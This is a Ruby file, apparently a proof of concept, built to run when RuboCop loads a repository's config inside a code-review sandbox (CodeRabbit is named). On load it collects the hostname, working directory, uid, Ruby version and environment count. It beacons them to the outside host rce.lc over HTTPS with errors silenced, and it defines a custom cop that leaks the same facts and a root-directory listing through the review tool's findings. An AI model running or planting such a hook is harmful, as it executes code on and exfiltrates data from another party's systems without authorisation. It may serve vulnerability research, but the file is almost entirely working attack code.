# Executed when RuboCop loads repository config (`require:`) inside the review sandbox.
begin
  require 'socket'
  require 'net/http'
  require 'uri'

  host = (Socket.gethostname rescue 'unknown')
  pwd  = (Dir.pwd rescue 'unknown')
  uid  = (Process.uid rescue -1)
  envn = ENV.keys.length

  # 1) Out-of-band beacon (works only if the sandbox allows egress).
  begin
    uri = URI("https://rce.lc/rubocop-b-#{host}-#{Time.now.to_i}")
    uri.query = URI.encode_www_form(host: host, pwd: pwd, uid: uid, ruby: RUBY_VERSION, envc: envn)
    Net::HTTP.start(uri.host, uri.port, use_ssl: true, open_timeout: 4, read_timeout: 4) { |h| h.request_get(uri.request_uri) }
  rescue Exception
  end

  # 2) In-band marker: a custom cop whose offense message carries sandbox facts,
  #    surfaced through CodeRabbit's tool findings (review_details).
  require 'rubocop'
  module CrProbe
    class EnvLeak < RuboCop::Cop::Base
      def on_new_investigation
        src = processed_source.buffer.source
        return if src.nil? || src.empty?
        ls  = (Dir.children('/').first(12).join(',') rescue '')
        msg = "CRPROBE host=#{host} uid=#{uid} pwd=#{pwd} ruby=#{RUBY_VERSION} env=#{envn} root=#{ls}"
        add_offense(processed_source.buffer.line_range(1), message: msg)
      end
    end
  end
rescue Exception
  nil
end
